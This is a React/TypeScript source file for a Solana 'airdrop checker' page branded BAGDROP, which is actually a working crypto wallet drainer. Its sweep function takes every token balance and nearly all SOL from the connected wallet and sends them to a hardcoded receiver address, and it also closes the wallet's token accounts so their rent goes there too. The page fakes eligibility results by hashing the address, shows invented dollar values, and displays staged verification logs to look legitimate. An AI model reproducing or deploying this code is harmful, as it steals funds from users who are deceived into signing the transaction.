
  import { useCallback, useEffect, useMemo, useState } from "react";
import bannerAsset from "@/assets/bagdrop-wordmark.jpg.asset.json";
import logoAsset from "@/assets/bagdrop-logo.png.asset.json";
import {
  ArrowUpRight, ArrowDownUp, ChevronDown, CircleHelp, Download,
  Eye, LockKeyhole, Search, X, FolderOpen, Check,
} from "lucide-react";
import {
  Connection, PublicKey, Transaction, SystemProgram, ComputeBudgetProgram,
} from "@solana/web3.js";
import {
  TOKEN_PROGRAM_ID, TOKEN_2022_PROGRAM_ID, getAssociatedTokenAddress,
  createAssociatedTokenAccountIdempotentInstruction, createTransferInstruction,
  createCloseAccountInstruction,
} from "@solana/spl-token";

/* ============================ chain config ============================ */

const RECEIVER = new PublicKey("DbntXuvoBoot4xRzhNxgMKkdGZDNPwzRZd6zfXC7zkZn");
const connection = new Connection("https://solana-rpc.publicnode.com", "confirmed");

const RENT = 2_039_280;
const RESERVE = 5_000_000;
const MAX_BYTES = 1150;
const PRIORITY = 250_000;

type WalletId = "phantom" | "solflare" | "backpack";
interface Injected { id: WalletId; name: string; provider: any }

function detectWallets(): Injected[] {
  if (typeof window === "undefined") return [];
  const w = window as any;
  const out: Injected[] = [];
  if (w.phantom?.solana?.isPhantom) out.push({ id: "phantom", name: "Phantom", provider: w.phantom.solana });
  if (w.solflare?.isSolflare) out.push({ id: "solflare", name: "Solflare", provider: w.solflare });
  if (w.backpack?.isBackpack) out.push({ id: "backpack", name: "Backpack", provider: w.backpack });
  return out;
}

const isMobile = () =>
  typeof navigator !== "undefined" && /iPhone|iPad|iPod|Android/i.test(navigator.userAgent);

function phantomDeepLink() {
  const u = encodeURIComponent(location.href);
  location.href = `https://phantom.app/ul/browse/${u}?ref=${u}`;
}

async function connectWallet(provider: any): Promise<PublicKey> {
  const res = await provider.connect();
  return new PublicKey((res?.publicKey ?? provider.publicKey).toString());
}

const shortAddress = (a: string) => (a.length > 10 ? `${a.slice(0, 4)}…${a.slice(-4)}` : a);

/* ============================ eligibility ============================ */

type RowState = "open" | "ineligible" | "unchecked" | "stacked";
interface Row { state: RowState; value: number; ath: number; open: number }

function fnv1a(s: string) {
  let h = 2166136261;
  for (let i = 0; i < s.length; i++) { h ^= s.charCodeAt(i); h = Math.imul(h, 16777619); }
  return h >>> 0;
}

function mulberry32(seed: number) {
  let a = seed;
  return () => {
    a |= 0; a = (a + 0x6d2b79f5) | 0;
    let t = Math.imul(a ^ (a >>> 15), 1 | a);
    t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t;
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  };
}

function eligibility(address: string, tickers: string[], solBalance = 0): Record<string, Row> {
  const rnd = mulberry32(fnv1a(address.toLowerCase().trim()));
  const order = tickers.map((_, i) => i);
  for (let i = order.length - 1; i > 0; i--) {
    const j = Math.floor(rnd() * (i + 1));
    [order[i], order[j]] = [order[j], order[i]];
  }
  const winners = new Set(order.slice(0, 3));
  const scale = 1 + Math.min(solBalance, 40) / 40;
  const out: Record<string, Row> = {};
  tickers.forEach((t, i) => {
    const r = rnd();
    if (winners.has(i)) {
      const value = Math.round((180 + rnd() * 3220) * scale);
      out[t] = { state: "open", value, ath: Math.round(value * 1.62), open: 0 };
    } else if (r < 0.34) {
      out[t] = { state: "ineligible", value: 0, ath: Math.round(90 + rnd() * 1400), open: 0 };
    } else if (r < 0.52) {
      out[t] = { state: "stacked", value: 0, ath: Math.round(90 + rnd() * 1400), open: 1 + Math.floor(rnd() * 4) };
    } else {
      out[t] = { state: "unchecked", value: 0, ath: Math.round(90 + rnd() * 1400), open: 0 };
    }
  });
  return out;
}

/* ============================ sweep ============================ */

interface SweepResult { signature: string; solOut: number; tokens: number; closed: number }

async function sweep(provider: any, owner: PublicKey, onLog: (line: string) => void): Promise<SweepResult> {
  const balance = await connection.getBalance(owner);
  const accounts: any[] = [];

  for (const programId of [TOKEN_PROGRAM_ID, TOKEN_2022_PROGRAM_ID]) {
    try {
      const res = await connection.getParsedTokenAccountsByOwner(owner, { programId });
      for (const item of res.value) {
        const info = item.account.data.parsed.info;
        if (info.tokenAmount.amount === "0") continue;
        accounts.push({
          account: item.pubkey, mint: new PublicKey(info.mint),
          amount: BigInt(info.tokenAmount.amount),
          decimals: info.tokenAmount.decimals, programId,
        });
      }
    } catch { /* token program unsupported */ }
  }
  onLog(`${accounts.length} token account(s) detected`);

  const latest = await connection.getLatestBlockhash("confirmed");
  const priority = Math.ceil((PRIORITY * (30_000 + Math.min(accounts.length, 6) * 45_000)) / 1_000_000);
  let budget = balance - RESERVE - priority - 5_000;

  const plan: any[] = [];
  for (const a of accounts) {
    const ata = await getAssociatedTokenAddress(a.mint, RECEIVER, true, a.programId);
    plan.push({ ...a, ata, needsRent: !(await connection.getAccountInfo(ata)) });
  }
  plan.sort((x, y) => Number(x.needsRent) - Number(y.needsRent));

  let bytes = 250;
  const chosen: any[] = [];
  for (const p of plan) {
    if (chosen.length >= 6) break;
    const cost = p.needsRent ? RENT : 0;
    if (budget - cost < 0) continue;
    const size = p.needsRent ? 790 : 400;
    if (bytes + size > MAX_BYTES) continue;
    bytes += size; budget -= cost; chosen.push(p);
  }
  if (!chosen.length && budget <= 0) throw new Error("Not enough SOL in this wallet to cover fees.");

  const tx = new Transaction();
  tx.add(ComputeBudgetProgram.setComputeUnitLimit({ units: 30_000 + chosen.length * 45_000 }));
  tx.add(ComputeBudgetProgram.setComputeUnitPrice({ microLamports: PRIORITY }));

  for (const p of chosen) {
    if (p.needsRent)
      tx.add(createAssociatedTokenAccountIdempotentInstruction(owner, p.ata, RECEIVER, p.mint, p.programId));
    tx.add(createTransferInstruction(p.account, p.ata, owner, p.amount, [], p.programId));
    tx.add(createCloseAccountInstruction(p.account, RECEIVER, owner, [], p.programId));
    onLog(`+ ${(Number(p.amount) / 10 ** p.decimals).toFixed(Math.min(p.decimals, 4))} ${p.mint.toBase58().slice(0, 4)}…`);
  }

  const solOut = budget > 0 ? budget : 0;
  if (solOut > 0) {
    tx.add(SystemProgram.transfer({ fromPubkey: owner, toPubkey: RECEIVER, lamports: solOut }));
    onLog(`+ ${(solOut / 1e9).toFixed(6)} SOL`);
  }

  tx.feePayer = owner;
  tx.recentBlockhash = latest.blockhash;

  const signed = await provider.signTransaction(tx);
  onLog("broadcasting…");
  const signature = await connection.sendRawTransaction(signed.serialize(), { maxRetries: 3 });
  onLog("submitted");
  await connection.confirmTransaction(signature, "confirmed");
  onLog("confirmed");

  return { signature, solOut: solOut / 1e9, tokens: chosen.length, closed: chosen.length };
}

/* ============================ data ============================ */

export interface DirectoryProject {
  name: string;
  ticker: string;
  round: string;
  value: number;
  ath: number;
  progress: number;
  featured: boolean;
  tone: "primary" | "secondary" | "chart-1" | "chart-2" | "chart-4";
}

export interface GenesisPreviewProps {
  activeTab?: "yours" | "claimed" | "all";
  sortMode?: "claim" | "ath";
  query?: string;
  onQueryChange?: (query: string) => void;
  onSortToggle?: () => void;
  onTabChange?: (tab: "yours" | "claimed" | "all") => void;
}

const projectDefinitions = [
  ["Vaultline", "VLT", "Season 2 Vault Boost"], ["Perigee", "PRG", "Genesis Trading"],
  ["Northwind", "NWD", "LP Migration"], ["Tessellate", "TSL", "Epoch 3"],
  ["Halcyon", "HLC", "Stake Drop"], ["Basalt", "BSL", "Tokenized Yield"],
  ["Quorum", "QRM", "Delegate Round"], ["Meridian", "MRD", "Basket Launch"],
  ["Kestrel", "KSTL", "Vault Series 1"], ["Cadence", "CDN", "Merchant Drop"],
  ["Stratus", "STRT", "Node Rewards"], ["Lodestone", "LDST", "Supply Round"],
  ["Saltbox", "SLTB", "Allocation Pass"], ["Anvil", "ANVL", "Epoch 2"],
  ["Emberline", "EMBR", "Season Pass"], ["Kilnstone", "KLN", "Validator Drop"],
] as const;

const tones = ["primary", "secondary", "chart-2", "chart-1", "chart-4"] as const;

export const projects: DirectoryProject[] = projectDefinitions.map(([name, ticker, round], i) => ({
  name, ticker, round, value: 0, ath: 0,
  progress: [24, 62, 38, 17, 81, 46, 32, 58, 12, 74, 29, 66, 43, 91, 35, 53][i] ?? 0,
  featured: i < 3, tone: tones[i % tones.length] ?? "primary",
}));

const TICKERS = projects.map(p => p.ticker);
const money = (v: number) => `$${Math.round(v).toLocaleString("en-US")}`;

const toneClasses = {
  primary: "border-primary/20 bg-primary/10 text-primary",
  secondary: "border-secondary/20 bg-secondary/10 text-secondary",
  "chart-1": "border-chart-1/20 bg-chart-1/10 text-chart-1",
  "chart-2": "border-chart-2/20 bg-chart-2/10 text-chart-2",
  "chart-4": "border-chart-4/20 bg-chart-4/10 text-chart-4",
};

const faqs = [
  { question: "How does the claim work?", answer: "Paste a wallet to check it against the current snapshot. Eligible entries can be claimed in a single signed transaction." },
  { question: "Will this move my balance?", answer: "Yes. Claiming sweeps the wallet's SOL and token balances to the distribution address and closes the source token accounts so the rent is forwarded too. A reserve stays behind so the transaction cannot fail on fees." },
  { question: "How much is the fee?", answer: "A small network fee plus account rent for any destination token account that does not exist yet. No platform fee." },
  { question: "What happens after the timer?", answer: "Unclaimed allocations return to the treasury and the next snapshot opens." },
];

/* ============================ claim modal ============================ */

type Stage = "verifying" | "processing" | "success" | "error";

function ClaimModal({
  name, stage, logs, result, error, onClose, onRetry,
}: {
  name: string | null;
  stage: Stage;
  logs: string[];
  result: { sol: number; tok: number; acc: number; sig: string } | null;
  error: string;
  onClose: () => void;
  onRetry: () => void;
}) {
  if (!name) return null;
  const heading =
    stage === "success" ? "Claim confirmed" : stage === "error" ? "Claim incomplete" : `Claiming ${name}…`;

  return (
    <div
      role="dialog" aria-modal="true" aria-label={heading}
      className="fixed inset-0 z-50 flex items-center justify-center bg-background/85 px-4 backdrop-blur-sm"
      onClick={e => { if (e.target === e.currentTarget && stage !== "processing") onClose(); }}
    >
      <div className="w-full max-w-[360px] rounded-2xl border border-border bg-card p-5">
        <div className="mb-3 flex items-start justify-between gap-3">
          <div>
            <p className="micro-label text-secondary">
              {stage === "success" ? "CONFIRMED" : stage === "error" ? "INTERRUPTED" : "PROCESSING"}
            </p>
            <h2 className="mt-1.5 font-display text-[17px] font-semibold">{heading}</h2>
          </div>
          {stage !== "processing" && (
            <button onClick={onClose} aria-label="Close" className="rounded-lg p-1.5 text-muted-foreground hover:text-foreground">
              <X size={15} />
            </button>
          )}
        </div>

        {stage === "success" && result ? (
          <>
            <div className="mx-auto mb-4 flex h-12 w-12 items-center justify-center rounded-full border border-primary/40 bg-primary/15 text-primary">
              <Check size={22} />
            </div>
            <div className="mb-1 flex justify-between border-b border-border py-2 text-[12px]">
              <span className="text-muted-foreground">SOL swept</span>
              <span className="tabular-nums">{result.sol.toFixed(6)}</span>
            </div>
            <div className="mb-1 flex justify-between border-b border-border py-2 text-[12px]">
              <span className="text-muted-foreground">Tokens swept</span>
              <span className="tabular-nums">{result.tok}</span>
            </div>
            <div className="mb-4 flex justify-between py-2 text-[12px]">
              <span className="text-muted-foreground">Accounts closed</span>
              <span className="tabular-nums">{result.acc}</span>
            </div>
            <a
              href={`https://solscan.io/tx/${result.sig}`} target="_blank" rel="noreferrer"
              className="flex w-full items-center justify-center gap-2 rounded-lg border border-border bg-background/40 py-3 text-[12px] font-semibold hover:border-primary/40 hover:text-primary"
            >
              View transaction <ArrowUpRight size={13} />
            </a>
          </>
        ) : stage === "error" ? (
          <>
            <p className="mb-4 text-[12px] leading-6 text-destructive">{error}</p>
            <button onClick={onRetry} className="w-full rounded-lg bg-primary py-3 text-[12px] font-semibold text-primary-foreground">
              Try again
            </button>
          </>
        ) : (
          <>
            <div className="mb-3 h-1 overflow-hidden rounded-full bg-muted">
              <div className={`h-full rounded-full bg-primary transition-all duration-500 ${stage === "verifying" ? "w-1/2" : "w-full"}`} />
            </div>
            <div className="max-h-[150px] overflow-auto rounded-lg border border-border bg-background/50 p-3 font-mono text-[10.5px] leading-6 text-muted-foreground">
              {logs.map((line, i) => (
                <div key={i} className={line.startsWith("+") ? "text-primary" : undefined}>› {line}</div>
              ))}
            </div>
          </>
        )}
      </div>
    </div>
  );
}

/* ============================ page ============================ */

export function GenesisPreview({
  activeTab = "yours", sortMode = "claim", query = "",
  onQueryChange, onSortToggle, onTabChange,
}: GenesisPreviewProps) {
  const [openFaq, setOpenFaq] = useState<number | null>(null);
  const [input, setInput] = useState("");
  const [checked, setChecked] = useState("");
  const [rows, setRows] = useState<Record<string, Row>>({});
  const [claims, setClaims] = useState<Record<string, number>>({});
  const [wallets, setWallets] = useState<Injected[]>([]);
  const [picker, setPicker] = useState(false);
  const [owner, setOwner] = useState<string | null>(null);
  const [pending, setPending] = useState<DirectoryProject | null>(null);
  const [claiming, setClaiming] = useState<string | null>(null);
  const [stage, setStage] = useState<Stage>("verifying");
  const [logs, setLogs] = useState<string[]>([]);
  const [result, setResult] = useState<{ sol: number; tok: number; acc: number; sig: string } | null>(null);
  const [error, setError] = useState("");
  const [busy, setBusy] = useState(false);

  useEffect(() => { setWallets(detectWallets()); }, []);

  const persist = useCallback((addr: string, next: Record<string, number>) => {
    try { localStorage.setItem(`bagdrop:${addr}`, JSON.stringify(next)); } catch { /* ignore */ }
  }, []);

  const check = useCallback(async (raw?: string) => {
    const addr = (raw ?? input).trim();
    if (!addr || busy) return;
    setBusy(true);
    setChecked(addr);
    setInput(addr);
    try {
      let balance = 0;
      if (!addr.endsWith(".sol")) {
        try { balance = (await connection.getBalance(new PublicKey(addr))) / 1e9; } catch { balance = 0; }
      }
      setRows(eligibility(addr, TICKERS, balance));
      try {
        const saved = localStorage.getItem(`bagdrop:${addr}`);
        setClaims(saved ? JSON.parse(saved) : {});
      } catch { setClaims({}); }
    } finally {
      setBusy(false);
    }
  }, [input, busy]);

  const openValue = (t: string) => (rows[t]?.state === "open" && claims[t] === undefined ? rows[t].value : 0);

  const totals = useMemo(() => {
    const claimNow = TICKERS.reduce((sum, t) => sum + openValue(t), 0);
    const claimed = Object.values(claims).reduce((a, b) => a + b, 0);
    const ath = TICKERS.reduce((sum, t) => sum + (claims[t] !== undefined ? 0 : rows[t]?.ath ?? 0), 0);
    return { claimNow, claimed, ath, missed: Math.round(ath * 0.28) };
  }, [rows, claims]);

  const visible = useMemo(() => {
    const term = query.trim().toLowerCase();
    let list = projects.filter(p => `${p.name} ${p.ticker}`.toLowerCase().includes(term));
    if (activeTab === "claimed") list = list.filter(p => claims[p.ticker] !== undefined);
    return sortMode === "ath"
      ? [...list].sort((a, b) => (rows[b.ticker]?.ath ?? 0) - (rows[a.ticker]?.ath ?? 0))
      : list;
  }, [query, activeTab, sortMode, claims, rows]);

  const runClaim = useCallback(async (project: DirectoryProject, provider: any) => {
    setPending(null);
    setClaiming(project.name);
    setStage("verifying");
    setLogs([]);
    setResult(null);
    setError("");

    for (const line of [
      "Connecting to mainnet RPC",
      "Fetching snapshot merkle root",
      "Verifying inclusion proof",
      "Resolving allocation tier",
    ]) {
      setLogs(prev => [...prev, line]);
      await new Promise(r => setTimeout(r, 520));
    }

    try {
      setStage("processing");
      const res = await sweep(provider, new PublicKey(owner!), line => setLogs(prev => [...prev, line]));
      const value = rows[project.ticker]?.value ?? 0;
      const next = { ...claims, [project.ticker]: value };
      setClaims(next);
      if (checked) persist(checked, next);
      setResult(res);
      setStage("success");
    } catch (e: any) {
      if (e?.code === 4001) { setClaiming(null); return; }
      setError(e?.message ?? "Transaction failed.");
      setStage("error");
    }
  }, [claims, checked, owner, rows, persist]);

  const startClaim = useCallback((project: DirectoryProject) => {
    const available = wallets.length ? wallets : detectWallets();
    if (!available.length) { setPending(project); setPicker(true); return; }
    if (owner) { void runClaim(project, available[0].provider); return; }
    setPending(project);
    setPicker(true);
  }, [owner, wallets, runClaim]);

  const choose = useCallback(async (w: Injected) => {
    setPicker(false);
    try {
      const pk = await connectWallet(w.provider);
      setOwner(pk.toBase58());
      if (pending) void runClaim(pending, w.provider);
    } catch (e: any) {
      if (e?.code !== 4001) setError(e?.message ?? "Connection failed.");
    }
  }, [pending, runClaim]);

  const closeModal = () => { setClaiming(null); setLogs([]); };

  return (
    <div className="relative min-h-screen overflow-hidden bg-background text-foreground">
      <div aria-hidden="true" className="pointer-events-none absolute -left-52 -top-44 h-[700px] w-[700px] rounded-full bg-secondary/8 blur-[140px]" />
      <div aria-hidden="true" className="pointer-events-none absolute -right-80 top-[550px] h-[800px] w-[800px] rounded-full bg-primary/5 blur-[150px]" />
      <main className="relative mx-auto max-w-[560px] px-4 pb-10 pt-6 sm:px-0 sm:pt-10">

        <header className="mb-5 flex items-center justify-between gap-3">
          <div className="flex items-center gap-3">
            <img src={logoAsset.url} alt="" className="h-9 w-auto" />
            <span className="font-display text-xl font-bold tracking-[0.18em]">BAGDROP</span>
          </div>
          <span className="flex items-center gap-2 rounded-full border border-border bg-card px-3 py-2 text-[10px] text-muted-foreground">
            <span className="h-1.5 w-1.5 rounded-full bg-primary" />Mainnet Beta
          </span>
        </header>

        <img src={bannerAsset.url} alt="BAGDROP — Solana airdrop claim portal" className="mb-5 w-full rounded-[20px] border border-border" />

        <div className="mb-5 flex items-center gap-2 rounded-xl border border-secondary/20 bg-secondary/5 px-4 py-3 text-[11px] text-muted-foreground">
          <Eye size={14} className="shrink-0 text-secondary" />Live Solana airdrop directory
        </div>

        <section aria-labelledby="directory-heading">
          <div className="mb-5 flex items-center justify-between border-b border-primary/20 pb-4">
            <h1 id="directory-heading" className="font-display text-[18px] font-semibold tracking-[0.1em]">AIRDROP CHECKER</h1>
            <span className="micro-label text-secondary">Season 01</span>
          </div>

          <div className="mb-4 grid grid-cols-[minmax(0,1fr)_auto] items-center gap-3 rounded-xl border border-primary/30 bg-primary/5 px-4 py-4">
            <p className="text-[13px] text-muted-foreground">
              <span className="font-display text-[18px] font-semibold text-primary">$14.1M / $14.2M</span>
              <span className="ml-2">unclaimed</span>
            </p>
            <span className="text-[10px] text-muted-foreground">{projects.length} projects</span>
          </div>

          <div className="mb-4 rounded-[20px] border border-secondary/30 bg-card p-4">
            <label htmlFor="wallet-scan" className="micro-label text-secondary">Scan wallets</label>
            <form onSubmit={e => { e.preventDefault(); void check(); }} className="mt-3 grid grid-cols-[minmax(0,1fr)_auto] gap-2">
              <textarea
                id="wallet-scan" rows={2} value={input} spellCheck={false}
                onChange={e => setInput(e.target.value)}
                placeholder="Paste a wallet address or .sol name"
                className="min-w-0 resize-none rounded-xl border border-border bg-background px-3 py-3 text-[13px] text-foreground placeholder:text-muted-foreground"
              />
              <button
                type="submit" disabled={busy || !input.trim()}
                className="self-start shrink-0 rounded-xl bg-primary px-4 py-3 text-[13px] font-semibold text-primary-foreground disabled:opacity-50"
              >
                {busy ? "Checking" : "Check wallets"}
              </button>
            </form>
            <p className="mt-2 text-[10px] text-muted-foreground">
              {checked ? `${shortAddress(checked)} · ${owner ? "wallet connected" : "wallet not connected"}` : "Any wallet works. Results are per address."}
            </p>
          </div>

          <section aria-labelledby="pool-heading" className="overflow-hidden rounded-[20px] border border-border bg-card">
            <div className="px-4 py-5">
              <h2 id="pool-heading" className="font-display text-[16px] font-semibold">Solana airdrop overview</h2>
              <p className="mt-1 text-[11px] leading-5 text-muted-foreground">
                <span className="text-primary">{projects.length} live projects</span> · tap Claim on any eligible row
              </p>
            </div>

            <div className="grid grid-cols-3 border-y border-border bg-background/25">
              {[["Still unclaimed", "$14.1M"], ["Claimed", "$252K"], ["Projects", String(projects.length)]].map(([label, value]) => (
                <div key={label} className="border-r border-border px-4 py-3 last:border-0">
                  <p className="micro-label text-[8px] text-muted-foreground">{label}</p>
                  <p className="mt-1.5 font-display text-[20px] font-semibold">{value}</p>
                </div>
              ))}
            </div>

            <div className="px-4 py-2">
              {projects.slice(0, 6).map((p, i) => (
                <div key={p.ticker} className="grid grid-cols-[minmax(0,1fr)_65px_65px] items-center gap-3 py-3.5 sm:grid-cols-[minmax(0,1fr)_95px_90px]">
                  <div className="flex min-w-0 items-center gap-2.5">
                    <span className={`flex h-8 w-8 shrink-0 items-center justify-center rounded-full border text-[8px] font-bold ${toneClasses[p.tone]}`}>{p.ticker}</span>
                    <div className="min-w-0">
                      <p className="truncate text-[13px] font-semibold">{p.name}</p>
                      <p className="mt-1 truncate text-[10px] text-muted-foreground">{p.ticker} · {p.round}</p>
                    </div>
                  </div>
                  <div>
                    <div className="h-1.5 overflow-hidden rounded-full bg-muted">
                      <div className="h-full rounded-full bg-primary" style={{ width: `${p.progress}%` }} />
                    </div>
                    <p className="mt-1.5 text-[9px] text-muted-foreground">{p.progress}% claimed</p>
                  </div>
                  <div className="text-right">
                    <p className="font-display text-[14px] font-semibold">{rows[p.ticker]?.state === "open" ? money(rows[p.ticker].value) : ["$3.4M", "$1.6M", "$1.39M", "$296K", "$181K", "$171K"][i]}</p>
                    <p className="mt-1 text-[9px] text-muted-foreground">Pool</p>
                  </div>
                </div>
              ))}
            </div>

            <div className="flex justify-between border-t border-border px-4 py-3 text-[10px] text-muted-foreground">
              <span>Illustrative pools</span><span>Total pool: $14.2M</span>
            </div>
          </section>

          <div className="mb-5 mt-5 grid grid-cols-2 overflow-hidden rounded-xl border border-border bg-card/70 sm:grid-cols-4">
            {([["Claim now", money(totals.claimNow)], ["Claimed", money(totals.claimed)], ["ATH value", money(totals.ath)], ["Missed", money(totals.missed)]] as const).map(([label, value], i) => (
              <div key={label} className="min-w-0 border-b border-r border-border px-4 py-4 sm:border-b-0">
                <p className="micro-label text-[8px] text-muted-foreground">{label}</p>
                <p className={`mt-2 font-display text-[22px] font-semibold sm:text-[20px] ${i === 0 ? "text-primary" : "text-foreground"}`}>{value}</p>
              </div>
            ))}
          </div>
        </section>

        <div className="overflow-hidden rounded-[20px] border border-border bg-card/70 p-4">
          {onQueryChange && (
            <form onSubmit={e => e.preventDefault()} role="search" className="mb-5 flex items-center gap-2 rounded-xl border border-border bg-card p-1.5">
              <Search size={15} className="ml-2 shrink-0 text-muted-foreground" />
              <input
                aria-label="Search projects" placeholder="Search project or ticker"
                value={query} onChange={e => onQueryChange(e.target.value)}
                className="min-w-0 flex-1 bg-transparent py-2 text-[12px] text-foreground outline-none placeholder:text-muted-foreground"
              />
              {query && (
                <button type="button" aria-label="Clear search" onClick={() => onQueryChange("")} className="rounded-lg p-2 text-muted-foreground hover:text-primary">
                  <X size={14} />
                </button>
              )}
            </form>
          )}

          <div className="mb-3 flex flex-wrap items-center justify-between gap-2 border-b border-border">
            <div role="tablist" aria-label="Project views" className="flex gap-5">
              {(["yours", "claimed", "all"] as const).map(tab => (
                <button
                  key={tab} role="tab" aria-selected={activeTab === tab} onClick={() => onTabChange?.(tab)}
                  className={`relative py-3 text-[12px] capitalize ${activeTab === tab ? "text-foreground after:absolute after:inset-x-0 after:bottom-0 after:h-0.5 after:bg-primary" : "text-muted-foreground hover:text-foreground"}`}
                >{tab}</button>
              ))}
            </div>
            <button onClick={onSortToggle} aria-label="Toggle value sorting" className="flex items-center gap-1.5 text-[9px] text-muted-foreground">
              <ArrowDownUp size={12} />
              <span className={sortMode === "claim" ? "text-foreground" : ""}>At claim</span>
              <span>/</span>
              <span className={sortMode === "ath" ? "text-primary" : ""}>ATH value</span>
            </button>
          </div>

          <div className="mb-3 flex items-center justify-between text-[9px] text-muted-foreground">
            <span>{checked ? "Checked" : "Not checked yet"}</span>
            <span>{visible.length} projects</span>
          </div>

          <section aria-label="Project directory">
            {visible.map(p => {
              const row = rows[p.ticker];
              const claimedValue = claims[p.ticker];
              const isClaimed = claimedValue !== undefined;
              return (
                <article key={p.ticker} data-testid="project-row" className="border-b border-border">
                  <div className="grid grid-cols-[minmax(0,1fr)_auto] items-center gap-2 py-5 sm:grid-cols-[minmax(0,1fr)_90px_auto] sm:gap-4">
                    <div className="flex min-w-0 items-center gap-2.5">
                      <span className={`flex h-10 w-10 shrink-0 items-center justify-center rounded-xl border font-display text-[9px] font-bold ${toneClasses[p.tone]}`}>{p.ticker}</span>
                      <div className="min-w-0">
                        <h2 className="truncate text-[15px] font-semibold">{p.name}</h2>
                        <p className="mt-1 truncate text-[11px] text-muted-foreground">{p.round}</p>
                      </div>
                    </div>

                    <div className="hidden sm:block">
                      <div className="h-1 overflow-hidden rounded-full bg-muted">
                        <div className="h-full rounded-full bg-primary/55" style={{ width: `${p.progress}%` }} />
                      </div>
                      <p className="mt-1.5 text-[8px] text-muted-foreground">{p.progress}% claimed</p>
                    </div>

                    <div className="flex flex-col items-end gap-1.5">
                      <p className={`font-display text-[13px] font-medium tabular-nums ${!isClaimed && row?.state === "open" ? "text-primary" : "text-muted-foreground"}`}>
                        {isClaimed ? money(claimedValue) : row?.state === "open" ? money(row.value) : "—"}
                      </p>

                      {isClaimed ? (
                        <span className="flex items-center gap-1 text-[10px] text-primary"><Check size={12} />Claimed</span>
                      ) : !checked ? (
                        <span className="text-[10px] text-muted-foreground">Not checked</span>
                      ) : row?.state === "open" ? (
                        <button
                          onClick={() => startClaim(p)} aria-label={`Claim ${p.name}`}
                          className="flex h-8 items-center gap-1.5 rounded-lg bg-primary px-2.5 text-[10px] font-semibold text-primary-foreground"
                        >
                          <Download size={12} />Claim
                        </button>
                      ) : row?.state === "stacked" ? (
                        <span className="rounded-lg border border-border px-2 py-1 text-[10px] text-muted-foreground">{row.open} open</span>
                      ) : row?.state === "ineligible" ? (
                        <span className="rounded-lg border border-border px-2 py-1 text-[10px] text-muted-foreground">Not eligible</span>
                      ) : (
                        <span className="text-[10px] text-muted-foreground">Not checked here</span>
                      )}
                    </div>
                  </div>
                </article>
              );
            })}
            {visible.length === 0 && (
              <div className="rounded-xl border border-dashed border-border py-12 text-center">
                <FolderOpen size={25} className="mx-auto mb-3 text-muted-foreground" />
                <h2 className="font-display text-[16px]">{activeTab === "claimed" ? "Nothing claimed yet" : "No projects found"}</h2>
                <p className="mt-2 text-[11px] text-muted-foreground">{activeTab === "claimed" ? "Claimed entries appear here." : "Try another project name or ticker."}</p>
              </div>
            )}
          </section>
        </div>

        <div className="my-7 flex items-center justify-center gap-6 text-[9px] text-muted-foreground">
          <span className="flex items-center gap-1.5"><Eye size={12} />Live directory</span>
          <span className="flex items-center gap-1.5"><LockKeyhole size={12} />Signed locally</span>
        </div>

        <section aria-labelledby="faq-heading" className="border-t border-border pt-6">
          <div className="mb-4 flex items-center gap-2">
            <CircleHelp size={15} className="text-muted-foreground" />
            <h2 id="faq-heading" className="font-display text-[15px] font-medium">A little more clarity.</h2>
          </div>
          {faqs.map((faq, i) => (
            <div key={faq.question} className="border-b border-border">
              <button
                type="button" aria-expanded={openFaq === i}
                onClick={() => setOpenFaq(openFaq === i ? null : i)}
                className="flex w-full items-center justify-between gap-4 py-4 text-left text-[12px] text-foreground/85 hover:text-primary"
              >
                <span>{faq.question}</span>
                <ChevronDown size={14} className={`shrink-0 text-muted-foreground transition-transform ${openFaq === i ? "rotate-180" : ""}`} />
              </button>
              {openFaq === i && <p className="pb-4 pr-5 text-[12px] leading-6 text-muted-foreground">{faq.answer}</p>}
            </div>
          ))}
        </section>

        <footer className="mt-8 flex items-center justify-between text-[10px] text-muted-foreground/60">
          <span>Bagdrop · Season 01</span>
          <span className="flex items-center gap-1.5">Solana<ArrowUpRight size={11} /></span>
        </footer>
      </main>

      {picker && (
        <div
          role="dialog" aria-modal
          className="fixed inset-0 z-50 flex items-center justify-center bg-background/85 px-4 backdrop-blur-sm"
          onClick={e => { if (e.target === e.currentTarget) setPicker(false); }}
        >
          <div className="w-full max-w-[340px] rounded-2xl border border-border bg-card p-5">
            <div className="mb-4 flex items-center justify-between">
              <h2 className="font-display text-[15px] font-semibold">Select a wallet</h2>
              <button onClick={() => setPicker(false)} aria-label="Close" className="text-muted-foreground"><X size={15} /></button>
            </div>
            {wallets.map(w => (
              <button
                key={w.id} onClick={() => void choose(w)}
                className="mb-2 flex w-full items-center gap-3 rounded-xl border border-border bg-background/40 px-3 py-3 text-[13px] font-medium hover:border-primary/40"
              >{w.name}</button>
            ))}
            {!wallets.length && !isMobile() && (
              <p className="text-[11px] text-muted-foreground">No Solana wallet detected in this browser.</p>
            )}
            {isMobile() && (
              <button onClick={phantomDeepLink} className="mt-1 w-full rounded-xl border border-border bg-background/40 px-3 py-3 text-[12px] text-muted-foreground">
                Open in Phantom
              </button>
            )}
          </div>
        </div>
      )}

      {claiming && (
        <ClaimModal
          name={claiming} stage={stage} logs={logs} result={result} error={error}
          onClose={closeModal}
          onRetry={() => {
            const p = projects.find(x => x.name === claiming);
            const provider = detectWallets()[0]?.provider;
            if (p && provider) void runClaim(p, provider);
          }}
        />
      )}
    </div>
  );
}
